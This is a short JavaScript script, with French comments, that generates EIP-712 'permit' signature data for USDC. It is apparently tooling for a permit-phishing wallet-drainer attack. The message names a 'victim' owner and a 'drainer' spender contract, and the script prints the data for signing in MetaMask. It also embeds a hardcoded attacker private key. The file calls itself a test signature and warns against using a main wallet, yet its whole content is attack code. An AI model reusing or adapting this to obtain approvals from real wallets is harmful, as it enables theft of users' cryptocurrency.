// Script pour générer une signature de test pour l'attaque Permit
import { createWalletClient, http, parseEther, createPublicClient } from 'viem';
import { mainnet, sepolia } from 'viem/chains';
import { privateKeyToAccount } from 'viem/accounts';
import { recoverTypedDataAddress } from 'viem/utils';

// Configuration
const NETWORK = process.env.NETWORK || 'sepolia';
const IS_MAINNET = NETWORK === 'mainnet';
const PRIVATE_KEY = process.env.ATTACKER_PRIVATE_KEY || '0x673ebe9efb1fc70b93a710472c355224672630cfdb9ac88facef8c886f436e8f';

// Adresse du token (USDC sur mainnet)
const TOKEN_ADDRESS = IS_MAINNET 
  ? '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48'
  : '0x1c7D4B196Cb0C7B01d743Fbc6116a902379C7238'; // Token de test Sepolia

const account = privateKeyToAccount(PRIVATE_KEY);

// EIP-712 Typed Data pour permit()
const permitTypedData = {
  domain: {
    name: 'USD Coin',
    version: '1',
    chainId: IS_MAINNET ? 1 : 11155111, // Mainnet: 1, Sepolia: 11155111
    verifyingContract: TOKEN_ADDRESS,
  },
  types: {
    Permit: [
      { name: 'owner', type: 'address' },
      { name: 'spender', type: 'address' },
      { name: 'value', type: 'uint256' },
      { name: 'nonce', type: 'uint256' },
      { name: 'deadline', type: 'uint256' },
    ],
  },
  primaryType: 'Permit',
  message: {
    owner: '0xVictimAddressHere', // À remplacer par l'adresse de la victime
    spender: '0xDrainerContractAddressHere', // À remplacer par l'adresse du drainer
    value: '1000000', // 1 USDC (6 décimales)
    nonce: '0',
    deadline: Math.floor(Date.now() / 1000) + 3600, // 1 heure
  },
};

console.log('Typed Data pour signature:');
console.log(JSON.stringify(permitTypedData, null, 2));
console.log('\nCopiez cette structure dans MetaMask pour signer');
console.log('ATTENTION: Ne signez jamais avec votre wallet principal!');